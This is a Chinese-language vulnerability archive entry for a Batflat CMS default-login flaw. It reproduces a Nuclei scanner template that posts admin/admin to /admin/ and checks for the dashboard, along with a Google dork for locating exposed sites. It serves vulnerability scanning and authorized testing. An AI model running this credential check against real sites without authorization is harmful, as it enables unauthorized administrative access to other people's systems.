---
title: 'batflat-default-login: Batflat CMS - Default Login'
cve: ''
severity: 高危
type: ''
vendor: batflat
product: Batflat CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/batflat/batflat-default-login.yaml
biupoc_url: https://poc.biu.life/ti/eMSRCXYgkAdhUubwQeEMsiAN8TBd0j1L0KDZX09vLHcZVLYgciPYiIx6Dx8OZ4in4U5LCL9_N6awjceADSqM
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/batflat/batflat-default-login.yaml
- https://s4e.io/tools/batflat-cms-default-login-scanner
- https://www.exploit-db.com/exploits/49573
- https://cxsecurity.com/issue/WLB-2020010100
- https://github.com/sruupl/batflat
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/batflat-sqlite-exposure.yaml
- https://batflat.org/
- https://www.pecetowicz.pl/topic/jak-zainstalowac-batflat-cms-czy-jest-jakas-dokumentacja-104202/
---

# batflat-default-login: Batflat CMS - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eMSRCXYgkAdhUubwQeEMsiAN8TBd0j1L0KDZX09vLHcZVLYgciPYiIx6Dx8OZ4in4U5LCL9_N6awjceADSqM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Batflat CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Batflat CMS is vulnerable to default login vulnerability that most commonly affects devices having some pre-set (default) administrative credentials to access all configuration settings.

## PoC

```yaml
id: batflat-default-login

info:
  name: Batflat CMS - Default Login
  author: r3Y3r53
  severity: high
  description: |
    Batflat CMS is vulnerable to default login vulnerability that most commonly affects devices having some pre-set (default) administrative credentials to access all configuration settings.
  reference:
    - https://www.exploitalert.com/view-details.html?id=34749
    - https://cxsecurity.com/issue/WLB-2020010100
  classification:
    cpe: cpe:2.3:a:batflat:batflat:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: batflat
    product: batflat
    google-query: intext:"Powered by Batflat."
  tags: default-login,batflat,vuln

http:
  - raw:
      - |
        POST /admin/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&login=

    attack: pitchfork
    payloads:
      username:
        - "admin"
      password:
        - "admin"
    host-redirects: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "Batflat - Dashboard")'
        condition: and
# digest: 4a0a00473045022004cdc59bb0f9d7f1b1d1923a0349e94cc7c214aca26c1177d8f7467a17d5c8ef022100e9ed6d473927f70729452707cc07a3d3aa3ba833e73c424cd2214706618edf6c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_batflat-default-login-batflat-cms-default-login.yaml`](../../pocs/2025/2025_batflat-default-login-batflat-cms-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/batflat/batflat-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/batflat/batflat-default-login.yaml
- https://s4e.io/tools/batflat-cms-default-login-scanner
- https://www.exploit-db.com/exploits/49573
- https://cxsecurity.com/issue/WLB-2020010100
- https://github.com/sruupl/batflat
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/batflat-sqlite-exposure.yaml
- https://batflat.org/
- https://www.pecetowicz.pl/topic/jak-zainstalowac-batflat-cms-czy-jest-jakas-dokumentacja-104202/
